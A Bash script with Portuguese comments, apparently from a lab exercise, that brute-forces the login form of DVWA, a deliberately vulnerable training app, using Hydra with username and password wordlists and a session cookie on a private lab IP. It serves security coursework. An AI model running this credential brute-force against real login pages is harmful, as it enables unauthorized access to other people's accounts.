#!/usr/bin/env bash
# Cenario 2 - Forca bruta no formulario web do DVWA
#
# Usa o Hydra (http-post-form) por ser mais estavel que o modulo web-form do
# Medusa 2.2 para formularios. O Medusa 2.2 pode sofrer segmentation fault
# nesse modulo (vide evidencias/02_dvwa_webform_medusa_output.txt).
#
# IMPORTANTE sobre o DVWA real:
#   - O DVWA usa cookie de sessao (PHPSESSID) e, dependendo da versao, um token
#     anti-CSRF (user_token). Faca login manual uma vez, copie o PHPSESSID do
#     navegador e ajuste o nivel de seguranca para "low".
#   - A pagina de login do DVWA e /login.php e a area autenticada e /index.php.
#     Ajuste a condicao de falha ("F=") conforme a mensagem retornada.
#
# Uso: ./ataque_dvwa.sh <IP_ALVO> <PHPSESSID>
# Ex.: ./ataque_dvwa.sh 192.168.56.102 abcdef1234567890
set -eu
ALVO="${1:?Informe o IP do alvo. Ex.: ./ataque_dvwa.sh 192.168.56.102 <PHPSESSID>}"
SESSID="${2:-}"
DIR="$(cd "$(dirname "$0")/.." && pwd)"

COOKIE=""
[ -n "$SESSID" ] && COOKIE="&H=Cookie\\: PHPSESSID=$SESSID; security=low"

hydra -L "$DIR/wordlists/usuarios.txt" \
      -P "$DIR/wordlists/senhas.txt" \
      "$ALVO" http-post-form \
      "/login.php:username=^USER^&password=^PASS^&Login=Login${COOKIE}:F=Login failed" \
      -t 4 -f -o "$DIR/evidencias/dvwa_resultado.log"

# Dica: para a pagina vulneravel do DVWA (dvwa/vulnerabilities/brute/), o alvo e:
#   "/dvwa/vulnerabilities/brute/:username=^USER^&password=^PASS^&Login=Login:H=Cookie\: ...:F=incorrect"
